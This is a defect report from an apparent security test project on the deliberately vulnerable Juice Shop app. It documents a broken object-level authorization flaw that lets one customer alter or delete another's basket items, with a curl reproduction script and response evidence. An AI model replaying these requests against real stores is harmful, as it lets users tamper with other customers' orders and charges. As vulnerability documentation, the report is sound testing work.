# JS-002 A customer can change another customer's basket item

| Field       | Value                                                                                                                      |
| ----------- | -------------------------------------------------------------------------------------------------------------------------- |
| Severity    | S1 Critical                                                                                                                |
| Priority    | P1                                                                                                                         |
| Status      | Known (by design)                                                                                                          |
| Story       | US-26                                                                                                                      |
| OWASP       | A01:2025 Broken Access Control · API1:2023 Broken Object Level Authorization                                               |
| Environment | Juice Shop 20.2.0, `bkimminich/juice-shop:v20.2.0@sha256:8739101ade29358abb5469ee66ae78e582c97ed0a5543a4ad102e5fa5193526b` |
| Tracked by  | `targets/juice-shop/tests/api/access-control.spec.ts` (`DEFECTS.basketItemWrite`)                                          |

## Preconditions

Two signed-in customers, A and B. B has one item in the basket.

## Steps to reproduce

```bash
source docs/bugs/repro-env.sh
# Customer B puts one Apple Juice (product 1) in the basket.
ITEM_B=$(curl -s -X POST "$BASE/api/BasketItems" -H "Authorization: Bearer $TOKEN_B" -H 'Content-Type: application/json' \
  -d "{\"BasketId\":\"$BID_B\",\"ProductId\":1,\"quantity\":1}" | jget data.id)
# Customer A changes the quantity of B's item.
curl -s -w '\nHTTP %{http_code}\n' -X PUT "$BASE/api/BasketItems/$ITEM_B" -H "Authorization: Bearer $TOKEN_A" \
  -H 'Content-Type: application/json' -d '{"quantity":3}'
# B's basket now holds 3.
curl -s "$BASE/rest/basket/$BID_B" -H "Authorization: Bearer $TOKEN_B" | jget data.Products.0.BasketItem
```

## Expected

The `PUT` is refused with HTTP 403 (or 404) and B's item keeps quantity 1.

## Actual

HTTP 200. The item in B's basket now has quantity 3.

## Evidence

```text
{"status":"success","data":{"ProductId":1,"BasketId":29,"id":21,"quantity":3,"createdAt":"2026-12-07T12:24:13.097Z","updatedAt":"2026-12-07T12:24:13.469Z"}}
HTTP 200
{"ProductId":1,"BasketId":29,"id":21,"quantity":3,"createdAt":"2026-12-07T12:24:13.097Z","updatedAt":"2026-12-07T12:24:13.469Z"}
```

## Impact

Any customer can change what any other customer will be charged for. Item ids are sequential, so the attack needs no
guessing. `DELETE /api/BasketItems/<id>` has the same gap: with A's token it returned HTTP 200 and the item left B's
basket (checked on the same build). The tracked test covers `PUT`.
